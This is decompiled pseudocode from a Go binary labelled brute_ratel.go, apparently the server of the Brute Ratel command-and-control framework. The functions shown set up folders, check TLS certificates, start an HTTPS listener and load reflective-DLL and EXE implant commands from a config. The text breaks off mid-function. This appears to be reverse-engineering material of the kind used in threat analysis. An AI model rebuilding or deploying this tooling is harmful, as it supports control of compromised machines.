
/* ---- main.make_nec_Dirs  @ ./brute_ratel.go:28  ---- */
// main.make_nec_Dirs
__int64 __golang main.make_nec_Dirs(__int64 a1)
{
  __int64 v1; // r14
  __int64 result; // rax
  __int64 v3; // rax
  __int64 v4; // rbx
  __int64 v5; // rax
  __int64 v6; // [rsp+0h] [rbp-88h]
  __int64 v7; // [rsp+8h] [rbp-80h]
  __int64 v8; // [rsp+10h] [rbp-78h]
  __int64 v9; // [rsp+18h] [rbp-70h]
  __int128 v10; // [rsp+20h] [rbp-68h] BYREF
  __int128 v11; // [rsp+30h] [rbp-58h]
  char *v12; // [rsp+40h] [rbp-48h]
  _QWORD v13[2]; // [rsp+48h] [rbp-40h]
  _QWORD v14[6]; // [rsp+58h] [rbp-30h] BYREF
  _4__QWORDs v15; // 0:kr00_32.32

  while ( (unsigned __int64)v14 <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v12 = "logs";
  v13[0] = 4;
  v13[1] = "uploads";
  v14[0] = 7;
  v14[1] = "downloads";
  v14[2] = 9;
  v14[3] = "hosted";
  v14[4] = 6;
  for ( result = 0; result < 4; result = v6 + 1 )
  {
    v6 = result;
    v8 = 2 * result;
    v15 = os.Stat(v13[2 * result - 1], v13[2 * result]);
    if ( (unsigned __int8)os.underlyingErrorIs(v15._2, v15._3, qword_B59870, qword_B59878) != 0 )
    {
      v3 = os.MkdirAll(v13[v8 - 1], v13[v8], 511);
      if ( v3 != 0 )
      {
        v9 = v4;
        v7 = v3;
        v10 = 0;
        v11 = 0;
        v5 = runtime.convTstring(v13[v8 - 1], v13[v8]);
        *(_QWORD *)&v10 = &RTYPE_string;
        *((_QWORD *)&v10 + 1) = v5;
        *(_QWORD *)&v11 = *(_QWORD *)(v7 + 8);
        *((_QWORD *)&v11 + 1) = v9;
        log.Fatalf("Error creating directory: %s, %v", 32, &v10, 2, 2);
      }
    }
  }
  return result;
}


/* ---- main.verify_ssl_certificate  @ ./brute_ratel.go:40  ---- */
// main.verify_ssl_certificate
__int64 __golang main.verify_ssl_certificate(__int64 a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5)
{
  __int64 v5; // r14
  _QWORD *v6; // rax
  __int64 v7; // rcx
  __int64 v9; // rax
  __int64 v10; // rax
  __int64 v11; // rbx
  __int64 v12; // rcx
  __int64 v13; // rax
  _BYTE v14[32]; // [rsp+18h] [rbp-78h] BYREF
  _BYTE v15[24]; // [rsp+38h] [rbp-58h] BYREF
  char v16; // [rsp+50h] [rbp-40h] BYREF
  __int64 v17; // [rsp+58h] [rbp-38h]
  __int64 v18; // [rsp+60h] [rbp-30h]
  _QWORD *v19; // [rsp+68h] [rbp-28h]
  _QWORD *v20; // [rsp+70h] [rbp-20h]
  __int128 v21; // [rsp+78h] [rbp-18h] BYREF
  _2__QWORDs v22; // 0:kr00_16.16
  _2__QWORDs v23; // 0:kr10_16.16
  _2__QWORDs v24; // 0:kr50_16.16
  _2__QWORDs v25; // 0:kr80_16.16
  _2__QWORDs v26; // 0:kr90_16.16
  _2__QWORDs v27; // 0:krA0_16.16
  _2__QWORDs v28; // 0:krB0_16.16
  _2__QWORDs v29; // 0:krC0_16.16
  _3__QWORDs v30; // 0:kr60_24.24
  _5__QWORDs File; // 0:kr20_40.40

  while ( (unsigned __int64)&v16 <= *(_QWORD *)(v5 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  File = os.ReadFile(*(_QWORD *)qword_B59048, *(_QWORD *)(qword_B59048 + 8), qword_B59048, a4, a5);
  v10 = File._0;
  v11 = File._1;
  v12 = File._2;
  v17 = File._4;
  if ( File._3 != 0 )
  {
    v18 = File._0;
    v26 = ((_2__QWORDs (__golang *)(_QWORD))*(_QWORD *)(File._3 + 24LL))(File._4);
    v22 = runtime.concatstring2(0, "Error reading certificate file: ", 32, v26._0, v26._1);
    main.verbosity_logger(v22._0, v22._1);
    os.Exit(0);
    v10 = v18;
    v12 = File._2;
    v11 = File._1;
  }
  v6 = (_QWORD *)`encoding/pem.Decode`(v10, v11, v12);
  if ( v6 == nullptr )
  {
    v19 = nullptr;
    v27 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(File._3 + 24LL))(v17);
    v23 = runtime.concatstring2(v15, "Error decoding certificate: ", 28, v27._0, v27._1);
    main.verbosity_logger(v23._0, v23._1);
    os.Exit(0);
    v6 = v19;
  }
  v28 = `crypto/x509.ParseCertificate`(v6[3], v6[4], v6[5]);
  v13 = v28._0;
  v20 = (_QWORD *)v28._0;
  if ( v28._1 != 0 )
  {
    v29 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v28._1 + 24LL))(v7);
    v24 = runtime.concatstring2(v14, "Error parsing certificate: ", 27, v29._0, v29._1);
    main.verbosity_logger(v24._0, v24._1);
    v13 = os.Exit(0);
  }
  v30 = time.Now(v13);
  if ( (unsigned __int8)time.Time.After(v30._0, v30._1, v30._2, v20[89], v20[90], v20[91]) != 0 )
  {
    main.verbosity_logger((__int64)"The SSL certificate is expired. Renew your certificates", 55);
    return os.Exit(0);
  }
  else
  {
    v21 = 0;
    v9 = runtime.convT(&RTYPE_time.Time, v20 + 89);
    *(_QWORD *)&v21 = &RTYPE_time.Time;
    *((_QWORD *)&v21 + 1) = v9;
    v25 = fmt.Sprintf("SSL Certificate expires on: %v", 30, &v21, 1, 1);
    return main.verbosity_logger(v25._0, v25._1);
  }
}


/* ---- main.br_handler_api  @ ./brute_ratel.go:65  ---- */
// main.br_handler_api
void __golang main.br_handler_api(__int64 a1)
{
  __int64 v1; // r14
  __int64 v2; // rdx
  __int64 v3; // rdx
  __int64 v4; // rdx
  __int64 v5; // rax
  __int64 v6; // rbx
  __int64 v7; // [rsp+38h] [rbp-D0h]
  __int64 v8; // [rsp+40h] [rbp-C8h]
  __int64 v9; // [rsp+48h] [rbp-C0h]
  __int64 v10; // [rsp+58h] [rbp-B0h]
  void *v11; // [rsp+68h] [rbp-A0h]
  __int128 v12; // [rsp+70h] [rbp-98h] BYREF
  _QWORD v13[2]; // [rsp+80h] [rbp-88h] BYREF
  _QWORD v14[2]; // [rsp+90h] [rbp-78h] BYREF
  _QWORD v15[13]; // [rsp+A0h] [rbp-68h] BYREF
  `net/http.ServeMux` *`p_net/http.ServeMux`; // 0:^50.8
  `net/http.Server` *`p_net/http.Server`; // 0:rax.8
  _2__QWORDs v18; // 0:kr00_16.16

  while ( (unsigned __int64)v14 <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  `p_net/http.ServeMux` = (`net/http.ServeMux` *)runtime.newobject(&`RTYPE_net/http.ServeMux`);
  `net/http.(*ServeMux).Handle`(
    `p_net/http.ServeMux`,
    "/br_securechat",
    14,
    `go.itab.*http.HandlerFunc,*http.Handler`,
    &off_895698);
  `net/http.(*ServeMux).Handle`(`p_net/http.ServeMux`, L"/", 1, `go.itab.*http.HandlerFunc,*http.Handler`, off_895690);
  if ( *(_QWORD *)(qword_B59048 + 8) != 0 && *(_QWORD *)(qword_B59050 + 8) != 0 )
  {
    memset(v15, 0, 96);
    v15[0] = "Starting handler https://";
    v15[1] = 25;
    v2 = *(_QWORD *)(qword_B59028 + 8);
    v15[2] = *(_QWORD *)qword_B59028;
    v15[3] = v2;
    v15[4] = " with ";
    v15[5] = 6;
    v3 = *(_QWORD *)(qword_B59048 + 8);
    v15[6] = *(_QWORD *)qword_B59048;
    v15[7] = v3;
    v15[8] = &unk_84C011;
    v15[9] = 2;
    v4 = *(_QWORD *)(qword_B59050 + 8);
    v15[10] = *(_QWORD *)qword_B59050;
    v15[11] = v4;
    v18 = runtime.concatstrings(0, v15, 6, 6);
    main.verbosity_logger(v18._0, v18._1);
    v9 = *(_QWORD *)(qword_B59028 + 8);
    v11 = *(void **)qword_B59028;
    v8 = *(_QWORD *)(qword_B59048 + 8);
    v10 = *(_QWORD *)qword_B59050;
    v7 = *(_QWORD *)(qword_B59050 + 8);
    `p_net/http.Server` = (`net/http.Server` *)runtime.newobject(&`RTYPE_net/http.Server`);
    `p_net/http.Server`->Addr.len = v9;
    if ( dword_B89DB0 != 0 )
      *runtime.gcWriteBarrier1() = v11;
    `p_net/http.Server`->Addr.str = (uint8 *)v11;
    `p_net/http.Server`->Handler.tab = `go.itab.*http.ServeMux,*http.Handler`;
    if ( dword_B89DB0 != 0 )
      *runtime.gcWriteBarrier1() = `p_net/http.ServeMux`;
    `p_net/http.Server`->Handler.data = `p_net/http.ServeMux`;
    v5 = `net/http.(*Server).ListenAndServeTLS`(v10, v7, `p_net/http.ServeMux`, v8);
    v12 = 0;
    if ( v5 != 0 )
      v5 = *(_QWORD *)(v5 + 8);
    *(_QWORD *)&v12 = v5;
    *((_QWORD *)&v12 + 1) = v6;
    v13[0] = main.br_handler_api.Println.func1;
    v13[1] = &v12;
    v14[0] = 1;
    v14[1] = 1;
    `log.(*Logger).output`(qword_B59478, 0, 2, v13);
  }
  else
  {
    main.verbosity_logger((__int64)"No SSL cert/key provided. Exiting!", 34);
    os.Exit(0);
  }
  `sync.(*WaitGroup).Add`(&stru_B89D60, -1);
}


/* ---- main.register_rdll_commands  @ ./brute_ratel.go:79  ---- */
// main.register_rdll_commands
__int64 __golang main.register_rdll_commands(__int64 a1)
{
  __int64 v1; // r14
  int i; // eax
  int v3; // ecx
  int v4; // ebx
  int v5; // edi
  int v6; // esi
  int v7; // r8d
  int v8; // r9d
  int v9; // r10d
  int v10; // r11d
  __int64 v11; // rax
  RTYPE *v12; // rdx
  __int64 v13; // rax
  __int64 *v14; // rdx
  __int64 v15; // rdx
  __int64 v16; // rcx
  os.File *v17; // rdx
  void **v18; // r11
  __int64 v19; // rsi
  __int64 v20; // rdx
  void *v21; // rdx
  void *v22; // rsi
  void *v23; // r8
  void *v24; // rax
  void *v25; // rcx
  void *v26; // rdx
  __int64 v27; // rax
  void **v28; // rax
  void *v29; // rdx
  void **v30; // r11
  void **v31; // rax
  __int64 v32; // rdx
  void **v33; // r11
  __int64 v34; // rbx
  RTYPE *v35; // rdx
  RTYPE *v36; // rdx
  RTYPE *v37; // rdx
  RTYPE *v38; // rdx
  RTYPE *v39; // rdx
  __int64 v40; // rax
  double v41; // xmm0_8
  uint8 *v42; // r9
  __int64 v43; // r8
  uint8 *v44; // r11
  __int64 v45; // r10
  uint8 *v46; // r13
  __int64 v47; // r12
  uint8 *v48; // rax
  __int64 v49; // r15
  __int64 v50; // rcx
  uint8 *v51; // rdx
  void **v52; // r11
  __int64 v53; // rbx
  __int64 v54; // rax
  int v55; // eax
  int v56; // ecx
  int v57; // ebx
  int v58; // edi
  int v59; // esi
  int v60; // r8d
  int v61; // r9d
  int v62; // r10d
  int v63; // r11d
  __int64 v65; // rax
  int v66; // eax
  int v67; // ecx
  int v68; // ebx
  int v69; // edi
  int v70; // esi
  int v71; // r8d
  int v72; // r9d
  int v73; // r10d
  int v74; // r11d
  int v75; // eax
  int v76; // ecx
  int v77; // ebx
  int v78; // edi
  int v79; // esi
  int v80; // r8d
  int v81; // r9d
  int v82; // r10d
  int v83; // r11d
  int v84; // eax
  int v85; // ecx
  int v86; // ebx
  int v87; // edi
  int v88; // esi
  int v89; // r8d
  int v90; // r9d
  int v91; // r10d
  int v92; // r11d
  int v93; // eax
  int v94; // ecx
  int v95; // ebx
  int v96; // edi
  int v97; // esi
  int v98; // r8d
  int v99; // r9d
  int v100; // r10d
  int v101; // r11d
  int v102; // eax
  int v103; // ecx
  int v104; // ebx
  int v105; // edi
  int v106; // esi
  int v107; // r8d
  int v108; // r9d
  int v109; // r10d
  int v110; // r11d
  int v111; // eax
  int v112; // ecx
  int v113; // ebx
  int v114; // edi
  int v115; // esi
  int v116; // r8d
  int v117; // r9d
  int v118; // r10d
  int v119; // r11d
  int v120; // eax
  int v121; // ecx
  int v122; // ebx
  int v123; // edi
  int v124; // esi
  int v125; // r8d
  int v126; // r9d
  int v127; // r10d
  int v128; // r11d
  int v129; // eax
  int v130; // ecx
  int v131; // ebx
  int v132; // edi
  int v133; // esi
  int v134; // r8d
  int v135; // r9d
  int v136; // r10d
  int v137; // r11d
  int v138; // eax
  int v139; // ecx
  int v140; // ebx
  int v141; // edi
  int v142; // esi
  int v143; // r8d
  int v144; // r9d
  int v145; // r10d
  int v146; // r11d
  int v147; // eax
  int v148; // ecx
  int v149; // ebx
  int v150; // edi
  int v151; // esi
  int v152; // r8d
  int v153; // r9d
  int v154; // r10d
  int v155; // r11d
  __int64 v156; // r12
  __int64 v157; // r10
  __int64 v158; // rdx
  unsigned __int64 v159; // rax
  __int64 v160; // rbx
  int v161; // eax
  int v162; // ecx
  int v163; // ebx
  int v164; // edi
  int v165; // esi
  int v166; // r8d
  int v167; // r9d
  int v168; // r10d
  int v169; // r11d
  __int64 v170; // [rsp+60h] [rbp-2B0h]
  RTYPE *v171; // [rsp+68h] [rbp-2A8h]
  RTYPE *v172; // [rsp+70h] [rbp-2A0h]
  RTYPE *v173; // [rsp+78h] [rbp-298h]
  RTYPE *v174; // [rsp+80h] [rbp-290h]
  RTYPE *v175; // [rsp+88h] [rbp-288h]
  RTYPE *v176; // [rsp+90h] [rbp-280h] BYREF
  __int64 v177; // [rsp+98h] [rbp-278h]
  unsigned __int64 v178; // [rsp+A0h] [rbp-270h]
  __int64 v179; // [rsp+A8h] [rbp-268h]
  unsigned __int64 v180; // [rsp+B0h] [rbp-260h]
  void *v181; // [rsp+B8h] [rbp-258h]
  void *v182; // [rsp+C0h] [rbp-250h]
  void *v183; // [rsp+C8h] [rbp-248h]
  void *v184; // [rsp+D0h] [rbp-240h]
  __int64 v185; // [rsp+D8h] [rbp-238h]
  char v186[32]; // [rsp+E0h] [rbp-230h] BYREF
  char v187[32]; // [rsp+100h] [rbp-210h] BYREF
  os.File *v188; // [rsp+120h] [rbp-1F0h]
  __int64 v189; // [rsp+128h] [rbp-1E8h]
  __int64 v190; // [rsp+130h] [rbp-1E0h]
  __int64 v191; // [rsp+138h] [rbp-1D8h]
  __int64 v192; // [rsp+140h] [rbp-1D0h]
  _QWORD *v193; // [rsp+148h] [rbp-1C8h]
  __int64 v194; // [rsp+150h] [rbp-1C0h]
  __int64 v195; // [rsp+158h] [rbp-1B8h]
  __int64 v196; // [rsp+160h] [rbp-1B0h]
  __int64 v197; // [rsp+168h] [rbp-1A8h]
  __int64 v198; // [rsp+170h] [rbp-1A0h]
  __int64 v199; // [rsp+178h] [rbp-198h]
  void *v200; // [rsp+180h] [rbp-190h]
  void *v201; // [rsp+188h] [rbp-188h]
  main.badger_cmd_struct *v202; // [rsp+190h] [rbp-180h]
  __int64 v203; // [rsp+198h] [rbp-178h]
  __int128 v204; // [rsp+1A0h] [rbp-170h] BYREF
  _QWORD v205[2]; // [rsp+1B0h] [rbp-160h] BYREF
  __int128 v206; // [rsp+1C0h] [rbp-150h]
  _QWORD v207[12]; // [rsp+1D0h] [rbp-140h] BYREF
  _QWORD v208[12]; // [rsp+230h] [rbp-E0h] BYREF
  main.badger_cmd_struct v209; // [rsp+290h] [rbp-80h] BYREF
  __int64 v210; // [rsp+318h] [rbp+8h]
  __int64 v211; // [rsp+318h] [rbp+8h]
  $FBFB51C7F165842FF0A8A8FC29E814D8 *v212; // 0:rax.8
  main.badger_cmd_struct *v213; // 0:rax.8
  _2__QWORDs v214; // 0:kr00_16.16
  __QWORD__BYTE v215; // 0:kr10_16.16
  _2__QWORDs v216; // 0:kr20_16.16
  __QWORD__BYTE v217; // 0:kr30_16.16
  __QWORD__BYTE v218; // 0:kr60_16.16
  __QWORD__BYTE v219; // 0:kr70_16.16
  __QWORD__BYTE v220; // 0:kr80_16.16
  __QWORD__BYTE v221; // 0:kr90_16.16
  __QWORD__BYTE v222; // 0:krA0_16.16
  _2__QWORDs v223; // 0:krB0_16.16
  _2__QWORDs v224; // 0:krC0_16.16
  _2__QWORDs v225; // 0:krD0_16.16
  _2__QWORDs v226; // 0:kr160_16.16
  _3__QWORDs v227; // 0:krE0_24.24
  _3__QWORDs v228; // 0:kr108_24.24
  _3__QWORDs v229; // 0:kr120_24.24
  _4__QWORDs All; // 0:kr40_32.32
  _9__DWORDs v231; // 0:kr138_36.36

  while ( (unsigned __int64)&v176 <= *(_QWORD *)(v1 + 16) )
  {
    v211 = a1;
    runtime.morestack_noctxt(a1);
    a1 = v211;
  }
  v210 = a1;
  memset(v208, 0, sizeof(v208));
  for ( i = runtime.mapiterinit(&`RTYPE_map[string]interface {}`, a1, v208); ; i = runtime.mapiternext(v208) )
  {
    if ( v208[0] == 0 )
      return runtime.deferreturn(i, v4, v3, v5, v6, v7, v8, v9, v10);
    if ( *(RTYPE **)v208[1] != &`RTYPE_map[string]interface {}` )
      runtime.panicdottypeE(*(_QWORD *)v208[1], &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
    v170 = *(_QWORD *)(v208[0] + 8LL);
    v190 = *(_QWORD *)v208[0];
    v189 = *(_QWORD *)(v208[1] + 8LL);
    v215 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v189, "file_path", 9);
    v12 = *(RTYPE **)v215._0;
    if ( v215._1 == 0 )
    {
      v93 = main.verbosity_logger((__int64)"register_dll plugin does not have 'file_path' attribute", 55);
      return runtime.deferreturn(v93, v95, v94, v96, v97, v98, v99, v100, v101);
    }
    v193 = *(_QWORD **)(v215._0 + 8LL);
    v173 = v12;
    v13 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v189, "arch", 4);
    if ( *(RTYPE **)v13 != &RTYPE_string )
    {
      v84 = main.verbosity_logger((__int64)"register_dll plugin does not have 'arch' attribute", 50);
      return runtime.deferreturn(v84, v86, v85, v87, v88, v89, v90, v91, v92);
    }
    v14 = *(__int64 **)(v13 + 8);
    if ( v14[1] != 3
      || (*(_WORD *)(v15 = *v14) != 13944 || *(_BYTE *)(v15 + 2) != 52)
      && (*(_WORD *)v15 != 14456 || *(_BYTE *)(v15 + 2) != 54) )
    {
      v75 = main.verbosity_logger((__int64)"register_dll plugin has invalid 'arch' attribute", 48);
      return runtime.deferreturn(v75, v77, v76, v78, v79, v80, v81, v82, v83);
    }
    if ( v173 != &RTYPE_string )
      runtime.panicdottypeE(v173, &RTYPE_string, &`RTYPE_interface {}`);
    v177 = 3;
    v197 = v15;
    v216 = os.OpenFile(*v193, v193[1], 0, 0);
    if ( v216._1 != 0 )
    {
      v225 = ((_2__QWORDs (__golang *)(__int64))*(_QWORD *)(v216._1 + 24LL))(v16);
      v206 = 0;
      v205[0] = v173;
      v205[1] = v193;
      v65 = runtime.convTstring(v225._0, v225._1);
      *(_QWORD *)&v206 = &RTYPE_string;
      *((_QWORD *)&v206 + 1) = v65;
      v224 = fmt.Sprintf("Unable to read %s: %s\n", 22, v205, 2, 2);
      v66 = main.verbosity_logger(v224._0, v224._1);
      return runtime.deferreturn(v66, v68, v67, v69, v70, v71, v72, v73, v74);
    }
    v188 = (os.File *)v216._0;
    v212 = ($FBFB51C7F165842FF0A8A8FC29E814D8 *)runtime.newobject(&RTYPE_$FBFB51C7F165842FF0A8A8FC29E814D8);
    v212->.F = (uintptr)main.register_rdll_commands.func1;
    if ( dword_B89DB0 != 0 )
    {
      v18 = runtime.gcWriteBarrier1();
      v17 = v188;
      *v18 = v188;
    }
    else
    {
      v17 = v188;
    }
    v212->.autotmp_73 = v17;
    v231 = runtime.deferproc();
    if ( v231._0 != 0 )
      return runtime.deferreturn(v231._0, v231._1, v231._2, v231._3, v231._4, v231._5, v231._6, v231._7, v231._8);
    All = io.ReadAll(`go.itab.*os.File,*io.Reader`, v188);
    if ( All._3 != 0 )
    {
      v226 = ((_2__QWORDs (__golang *)(__int64, _QWORD))*(_QWORD *)(All._3 + 24LL))(v19, All._1);
      v206 = 0;
      v205[0] = v173;
      v205[1] = v193;
      v54 = runtime.convTstring(v226._0, v226._1);
      *(_QWORD *)&v206 = &RTYPE_string;
      *((_QWORD *)&v206 + 1) = v54;
      v223 = fmt.Sprintf("Unable to read %s: %s\n", 22, v205, 2, 2);
      v55 = main.verbosity_logger(v223._0, v223._1);
      return runtime.deferreturn(v55, v57, v56, v58, v59, v60, v61, v62, v63);
    }
    v182 = (void *)All._2;
    v181 = (void *)All._1;
    v200 = (void *)All._0;
    v217 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v189, "replace_str", 11);
    if ( v217._1 != 0 )
    {
      if ( *(RTYPE **)v217._0 != &`RTYPE_map[string]interface {}` )
        runtime.panicdottypeE(*(_QWORD *)v217._0, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
      v20 = *(_QWORD *)(v217._0 + 8LL);
      memset(v207, 0, sizeof(v207));
      runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v20, v207);
      v21 = v200;
      v22 = v181;
      v23 = v182;
      while ( v207[0] != 0 )
      {
        v156 = *(_QWORD *)v207[0];
        v157 = *(_QWORD *)(v207[0] + 8LL);
        if ( *(RTYPE **)v207[1] != &RTYPE_string )
          runtime.panicdottypeE(*(_QWORD *)v207[1], &RTYPE_string, &`RTYPE_interface {}`);
        v184 = v23;
        v179 = v157;
        v199 = v156;
        v183 = v22;
        v201 = v21;
        strings.Replace(2, 0, *(_QWORD *)(v207[1] + 8LL), &unk_84BFF9, 0, -1);
        v229 = runtime.stringtoslicebyte(v187);
        v198 = v229._0;
        v178 = v229._2;
        v159 = `encoding/hex.Decode`(v229._0, v229._1, v158, v178, v178);
        if ( v178 < v159 )
          runtime.panicSliceAcap(v159, v160, v159);
        if ( v160 != 0 )
        {
          v161 = main.verbosity_logger((__int64)"register_dll plugin has incorrect 'replace_str' attribute", 57);
          return runtime.deferreturn(v161, v163, v162, v164, v165, v166, v167, v168, v169);
        }
        v180 = v159;
        v227 = runtime.stringtoslicebyte(v186);
        v228 = bytes.Replace((_DWORD)v201, (_DWORD)v183, (_DWORD)v184, v227._0, v227._1, v227._2, v198, v180, v178, -1);
        v200 = (void *)v228._0;
        v181 = (void *)v228._1;
        v182 = (void *)v228._2;
        runtime.mapiternext(v207);
        v21 = v200;
        v22 = v181;
        v23 = v182;
      }
      v24 = v21;
      v25 = v22;
      v26 = v23;
    }
    else
    {
      v24 = v200;
      v25 = v181;
      v26 = v182;
    }
    v181 = v25;
    v200 = v24;
    v182 = v26;
    v27 = (unsigned int)__sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1);
    if ( (_DWORD)v27 != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v203 = runtime.makemap_small(v27);
    v28 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v203, v197, v177);
    v28[1] = v181;
    v28[2] = v182;
    if ( dword_B89DB0 != 0 )
    {
      v30 = runtime.gcWriteBarrier2();
      v29 = v200;
      *v30 = v200;
      v30[1] = *v28;
    }
    else
    {
      v29 = v200;
    }
    *v28 = v29;
    v31 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string]map[string][]uint8`, qword_B59148, v190, v170);
    if ( dword_B89DB0 != 0 )
    {
      v33 = runtime.gcWriteBarrier2();
      v32 = v203;
      *v33 = (void *)v203;
      v33[1] = *v31;
    }
    else
    {
      v32 = v203;
    }
    *v31 = (void *)v32;
    v34 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v34 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v34);
    v218 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v189, "description", 11);
    v35 = *(RTYPE **)v218._0;
    if ( v218._1 == 0 )
      break;
    v195 = *(_QWORD *)(v218._0 + 8LL);
    v175 = v35;
    v219 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v189, "artifact", 8);
    v36 = *(RTYPE **)v219._0;
    if ( v219._1 == 0 )
    {
      v138 = main.verbosity_logger((__int64)"register_dll plugin does not have 'artifact' attribute", 54);
      return runtime.deferreturn(v138, v140, v139, v141, v142, v143, v144, v145, v146);
    }
    v196 = *(_QWORD *)(v219._0 + 8LL);
    v176 = v36;
    v220 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v189, "mainArgs", 8);
    v37 = *(RTYPE **)v220._0;
    if ( v220._1 == 0 )
    {
      v129 = main.verbosity_logger((__int64)"register_dll plugin does not have 'mainArgs' attribute", 54);
      return runtime.deferreturn(v129, v131, v130, v132, v133, v134, v135, v136, v137);
    }
    v192 = *(_QWORD *)(v220._0 + 8LL);
    v172 = v37;
    v221 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v189, "optionalArg", 11);
    v38 = *(RTYPE **)v221._0;
    if ( v221._1 == 0 )
    {
      v120 = main.verbosity_logger((__int64)"register_dll plugin does not have 'optionalArg' attribute", 57);
      return runtime.deferreturn(v120, v122, v121, v123, v124, v125, v126, v127, v128);
    }
    v191 = *(_QWORD *)(v221._0 + 8LL);
    v171 = v38;
    v222 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v189, "example", 7);
    v39 = *(RTYPE **)v222._0;
    if ( v222._1 == 0 )
    {
      v111 = main.verbosity_logger((__int64)"register_dll plugin does not have 'example' attribute", 53);
      return runtime.deferreturn(v111, v113, v112, v114, v115, v116, v117, v118, v119);
    }
    v194 = *(_QWORD *)(v222._0 + 8LL);
    v174 = v39;
    v40 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v189, "minimumArgCount", 15);
    if ( *(RTYPE **)v40 != &RTYPE_float64 )
    {
      v102 = main.verbosity_logger((__int64)"register_dll plugin does not have 'minimumArgCount' attribute", 61);
      return runtime.deferreturn(v102, v104, v103, v105, v106, v107, v108, v109, v110);
    }
    if ( v175 != &RTYPE_string )
      runtime.panicdottypeE(v175, &RTYPE_string, &`RTYPE_interface {}`);
    if ( v176 != &RTYPE_string )
      runtime.panicdottypeE(v176, &RTYPE_string, &`RTYPE_interface {}`);
    if ( v172 != &RTYPE_string )
      runtime.panicdottypeE(v172, &RTYPE_string, &`RTYPE_interface {}`);
    if ( v171 != &RTYPE_string )
      runtime.panicdottypeE(v171, &RTYPE_string, &`RTYPE_interface {}`);
    if ( v174 != &RTYPE_string )
      runtime.panicdottypeE(v174, &RTYPE_string, &`RTYPE_interface {}`);
    v41 = **(double **)(v40 + 8);
    v42 = *(uint8 **)v195;
    v43 = *(_QWORD *)(v195 + 8);
    v44 = *(uint8 **)v196;
    v45 = *(_QWORD *)(v196 + 8);
    v46 = *(uint8 **)v192;
    v47 = *(_QWORD *)(v192 + 8);
    v48 = *(uint8 **)v191;
    v49 = *(_QWORD *)(v191 + 8);
    v50 = *(_QWORD *)(v194 + 8);
    v51 = *(uint8 **)v194;
    v185 = (__int64)v41;
    qmemcpy(&v209.description.len, unk_919F90, 112);
    v209.description.str = v42;
    v209.description.len = v43;
    v209.artifact.str = v44;
    v209.artifact.len = v45;
    v209.mainArgs.str = v46;
    v209.mainArgs.len = v47;
    v209.optionalArg.str = v48;
    v209.optionalArg.len = v49;
    v209.example.str = v51;
    v209.example.len = v50;
    v209.minimumArgCount = (__int64)v41;
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v213 = (main.badger_cmd_struct *)runtime.mapassign_faststr(
                                       &`RTYPE_map[string]main.badger_cmd_struct`,
                                       qword_B591D0,
                                       v190,
                                       v170);
    if ( dword_B89DB0 != 0 )
    {
      v202 = v213;
      v52 = runtime.gcWriteBarrier2();
      *v52 = (void *)v210;
      v52[1] = (void *)qword_B591A8;
      runtime.wbMove(&RTYPE_main.badger_cmd_struct, v213, &v209);
      v213 = v202;
    }
    *v213 = v209;
    qword_B591A8 = v210;
    v53 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v53 != 0 )
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v53);
    v204 = 0;
    v11 = runtime.convTstring(v190, v170);
    *(_QWORD *)&v204 = &RTYPE_string;
    *((_QWORD *)&v204 + 1) = v11;
    v214 = fmt.Sprintf("Loaded '%s' command from config file", 36, &v204, 1, 1);
    main.verbosity_logger(v214._0, v214._1);
  }
  v147 = main.verbosity_logger((__int64)"register_dll plugin does not have 'description' attribute", 57);
  return runtime.deferreturn(v147, v149, v148, v150, v151, v152, v153, v154, v155);
}


/* ---- main.register_rdll_commands.func1  @ ./brute_ratel.go:97  ---- */


/* ---- main.register_exe_commands  @ ./brute_ratel.go:171  ---- */
// main.register_exe_commands
__int64 __golang main.register_exe_commands(__int64 a1)
{
  __int64 v1; // r14
  int v2; // eax
  int v3; // ecx
  int v4; // ebx
  int v5; // edi
  int v6; // esi
  int v7; // r8d
  int v8; // r9d
  int v9; // r10d
  int v10; // r11d
  __int64 v11; // rax
  RTYPE *v12; // rdx
  __int64 v13; // rax
  __int64 *v14; // rdx
  __int64 v15; // rdx
  __int64 v16; // rcx
  os.File *v17; // rdx
  void **v18; // r11
  __int64 v19; // rsi
  __int64 v20; // rax
  void **v21; // rax
  void *v22; // rdx
  void **v23; // r11
  void **v24; // rax
  __int64 v25; // rdx
  void **v26; // r11
  __int64 v27; // rbx
  RTYPE *v28; // rdx
  RTYPE *v29; // rdx
  RTYPE *v30; // rdx
  RTYPE *v31; // rdx
  RTYPE *v32; // rdx
  __int64 v33; // rax
  double v34; // xmm0_8
  uint8 *v35; // r9
  __int64 v36; // r8
  uint8 *v37; // r11
  __int64 v38; // r10
  uint8 *v39; // r13
  __int64 v40; // r12
  uint8 *v41; // rax
  __int64 v42; // r15
  __int64 v43; // rcx
  uint8 *v44; // rdx
  void **v45; // r11
  __int64 v46; // rbx
  int v47; // eax
